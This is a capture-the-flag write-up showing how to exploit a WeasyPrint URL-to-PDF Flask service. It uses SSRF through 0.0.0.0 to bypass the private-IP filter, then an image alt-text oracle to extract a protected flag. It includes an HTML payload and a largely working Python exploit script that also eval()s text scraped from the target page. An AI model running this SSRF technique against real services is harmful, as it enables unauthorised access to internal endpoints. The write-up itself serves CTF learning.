## Challenge Description
> We needed an easy way to turn websites into PDF documents, so we implemented a simple flask app for that. Luckily, there are easy librarieres to do the hard work of print ing a website into a PDF...

> There's one particular endpoint we wanted to protect, so I'm providing you only that one function. The rest isn't as interesting anyway...

> 52.59.124.14:5002 
---

### Challenge Overview

Flask app converts URLs to PDFs using WeasyPrint 68.1. Protected `/admin/flag` endpoint returns HTTP 200 for correct character guesses, 404 for wrong ones. Requires localhost access without `X-Fetcher: internal` header.


### 1. Python ipaddress Bug (< 3.11)

```python
>>> ipaddress.ip_address("0.0.0.0").is_private
False  # Bug in Python < 3.11
```

On Linux, `0.0.0.0` routes to localhost, bypassing the private IP filter.

### 2. Port Confusion

External service on port 5002, but internal Flask runs on port 5000. Direct access via `http://0.0.0.0:5000/admin/flag`.

### 3. Image Alt Text Oracle

WeasyPrint behavior:
- **200 OK** → Image loads → Alt text hidden in PDF
- **404** → Image fails → Alt text visible in PDF


### Attack Steps

1. Host HTML with SSRF payloads via ngrok:
```html
<img src="http://0.0.0.0:5000/admin/flag?i=4&c=w" alt="M119">
```

2. Submit ngrok URL to converter
3. WeasyPrint renders and fetches images through `url_fetcher`
4. `0.0.0.0` passes `is_private` check → connects to localhost
5. Extract PDF text: missing marker = correct character

### Batch Optimization

Test 15 characters per request with unique markers (`M097`, `M098`, etc.). Missing marker indicates correct character: **13x speedup**.


```python
#!/usr/bin/env python3
import http.server, requests, subprocess, re, urllib.parse

TARGET = "http://52.59.124.14:5002"
CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-"

class OracleServer(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        params = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        i, chars = int(params.get("i", ["0"])[0]), params.get("chars", [""])[0]
        img_tags = [f'<img src="http://0.0.0.0:5000/admin/flag?i={i}&c={urllib.parse.quote(c)}" alt="M{ord(c):03d}">' for c in chars]
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(f"<!doctype html><html><body>{''.join(img_tags)}</body></html>".encode())

def solve_captcha(session):
    r = session.get(f"{TARGET}/")
    m = re.search(r'Math Challenge:\s*([^=]+)=\s*\?', r.text)
    return str(eval(m.group(1).strip())) if m else None

def convert(session, url):
    answer = solve_captcha(session)
    r = session.post(f"{TARGET}/convert", data={'url': url, 'captcha_answer': answer})
    return r.content if r.status_code == 200 and r.content[:4] == b'%PDF' else None

def extract_text(pdf):
    return subprocess.run(['pdftotext', '-', '-'], input=pdf, capture_output=True).stdout.decode()

def test_batch(session, ngrok_url, i, chars):
    pdf = convert(session, f"{ngrok_url}/oracle?i={i}&chars={urllib.parse.quote(chars)}")
    if not pdf: return None
    text = extract_text(pdf)
    for c in chars:
        if f"M{ord(c):03d}" not in text: return c
    return False

# Start server, setup ngrok, extract flag character by character
```

